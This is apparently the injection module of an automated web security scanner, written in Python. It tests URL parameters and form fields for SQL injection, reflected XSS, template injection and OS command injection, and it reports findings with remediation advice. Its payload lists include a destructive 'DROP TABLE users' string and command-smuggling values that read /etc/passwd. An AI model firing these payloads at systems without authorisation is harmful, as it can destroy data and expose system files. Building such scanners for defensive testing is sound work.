"""agents/injection/agent.py — SQLi, XSS, SSTI, CMDi"""
import asyncio, logging, re
from typing import List, Dict
from urllib.parse import urlencode, urlparse, parse_qs, urljoin
from agents.base.agent import BaseAgent
from shared.models.scan import AgentType, Finding, Severity, OWASPCategory, Evidence

logger = logging.getLogger(__name__)

SQLI_PAYLOADS = ["' OR '1'='1","' OR 1=1--","\" OR \"1\"=\"1","1' AND SLEEP(5)--",
                 "' UNION SELECT NULL,NULL--","admin'--","1; DROP TABLE users--"]
SQLI_ERRORS   = [r"you have an error in your sql syntax",r"warning: mysql",
                 r"unclosed quotation mark",r"ORA-\d{5}",r"Microsoft OLE DB",
                 r"SQLite3::",r"pg_query\(\)"]
XSS_PAYLOADS  = ["<script>alert('XSS')</script>","<img src=x onerror=alert(1)>",
                 "<svg onload=alert(1)>","'\"><script>alert(1)</script>"]
SSTI_MAP      = {"{{7*7}}":"49","${7*7}":"49","{{7*'7'}}":"7777777"}
CMD_PAYLOADS  = ["; ls -la","| whoami","`whoami`","$(whoami)","; cat /etc/passwd"]
CMD_INDICATORS= ["root:x:0:0","www-data","daemon","bin/bash"]


class InjectionAgent(BaseAgent):
    agent_type = AgentType.INJECTION

    async def run(self):
        endpoints  = self.task.config.get("endpoints", [])
        forms      = self.task.config.get("forms", [])
        logger.info(f"[Injection] {len(endpoints)} endpoints, {len(forms)} forms")

        tasks = []
        for ep in endpoints:
            if "?" in ep.get("url",""):
                tasks.append(self._test_url(ep["url"]))
        for form in forms:
            tasks.append(self._test_form(form))

        for i in range(0, len(tasks), 5):
            await asyncio.gather(*tasks[i:i+5], return_exceptions=True)

    async def _test_url(self, url: str):
        parsed = urlparse(url)
        for param in parse_qs(parsed.query).keys():
            await asyncio.gather(
                self._sqli(url, param, "GET"),
                self._xss(url, param, "GET"),
                self._ssti(url, param, "GET"),
                self._cmdi(url, param, "GET"),
            )

    async def _test_form(self, form: Dict):
        for inp in form.get("inputs",[]):
            await asyncio.gather(
                self._sqli(form["url"], inp, form["method"]),
                self._xss(form["url"],  inp, form["method"]),
                self._ssti(form["url"], inp, form["method"]),
            )

    async def _sqli(self, url, param, method):
        for payload in SQLI_PAYLOADS:
            resp = await self._inject(url, param, payload, method)
            if not resp: continue
            body = resp.text.lower()
            for pat in SQLI_ERRORS:
                if re.search(pat, body, re.I):
                    await self.report_finding(Finding(
                        scan_id=self.task.scan_id, agent_type=self.agent_type,
                        title=f"SQL Injection — '{param}'",
                        description=f"Error-based SQLi in parameter '{param}'. SQL error exposed in response.",
                        severity=Severity.CRITICAL, owasp_category=OWASPCategory.A03,
                        cvss_score=9.8, url=url, parameter=param,
                        evidence=Evidence(request=f"{method} {url}", response=resp.text[:300],
                                          parameter=param, payload=payload),
                        remediation="Use parameterized queries / prepared statements. Never concatenate user input into SQL."))
                    return
            if "SLEEP" in payload and resp.elapsed.total_seconds() > 4:
                await self.report_finding(Finding(
                    scan_id=self.task.scan_id, agent_type=self.agent_type,
                    title=f"Blind SQLi (Time-Based) — '{param}'",
                    description=f"Response delayed {resp.elapsed.total_seconds():.1f}s after SLEEP payload.",
                    severity=Severity.CRITICAL, owasp_category=OWASPCategory.A03,
                    cvss_score=9.1, url=url, parameter=param,
                    evidence=Evidence(request=f"{method} {url}", response=f"Delay: {resp.elapsed.total_seconds():.2f}s",
                                      parameter=param, payload=payload),
                    remediation="Use parameterized queries / prepared statements.")); return

    async def _xss(self, url, param, method):
        for payload in XSS_PAYLOADS:
            resp = await self._inject(url, param, payload, method)
            if resp and payload in resp.text:
                await self.report_finding(Finding(
                    scan_id=self.task.scan_id, agent_type=self.agent_type,
                    title=f"Reflected XSS — '{param}'",
                    description=f"Payload reflected unencoded in response for parameter '{param}'.",
                    severity=Severity.HIGH, owasp_category=OWASPCategory.A03,
                    cvss_score=7.4, url=url, parameter=param,
                    evidence=Evidence(request=f"{method} {url}", response=resp.text[:300],
                                      parameter=param, payload=payload),
                    remediation="HTML-encode all user output. Implement a strict Content-Security-Policy.")); return

    async def _ssti(self, url, param, method):
        for payload, expected in SSTI_MAP.items():
            resp = await self._inject(url, param, payload, method)
            if resp and expected in resp.text:
                await self.report_finding(Finding(
                    scan_id=self.task.scan_id, agent_type=self.agent_type,
                    title=f"Server-Side Template Injection — '{param}'",
                    description=f"Payload '{payload}' evaluated to '{expected}'. Can lead to RCE.",
                    severity=Severity.CRITICAL, owasp_category=OWASPCategory.A03,
                    cvss_score=9.8, url=url, parameter=param,
                    evidence=Evidence(request=f"{method} {url}", response=resp.text[:300],
                                      parameter=param, payload=payload),
                    remediation="Never pass user input to template engines directly. Use sandboxed environments.")); return

    async def _cmdi(self, url, param, method):
        for payload in CMD_PAYLOADS:
            resp = await self._inject(url, param, payload, method)
            if not resp: continue
            for indicator in CMD_INDICATORS:
                if indicator in resp.text:
                    await self.report_finding(Finding(
                        scan_id=self.task.scan_id, agent_type=self.agent_type,
                        title=f"OS Command Injection — '{param}'",
                        description=f"OS command output found in response. Full system compromise possible.",
                        severity=Severity.CRITICAL, owasp_category=OWASPCategory.A03,
                        cvss_score=10.0, url=url, parameter=param,
                        evidence=Evidence(request=f"{method} {url}", response=resp.text[:300],
                                          parameter=param, payload=payload),
                        remediation="Never pass user input to shell commands. Use safe language APIs instead.")); return

    async def _inject(self, url, param, payload, method):
        try:
            if method == "GET":
                p = urlparse(url)
                params = parse_qs(p.query)
                params[param] = [payload]
                return await self.get(p._replace(query=urlencode(params, doseq=True)).geturl())
            else:
                return await self.post(url, data={param: payload})
        except Exception as e:
            logger.debug(f"Inject error: {e}"); return None
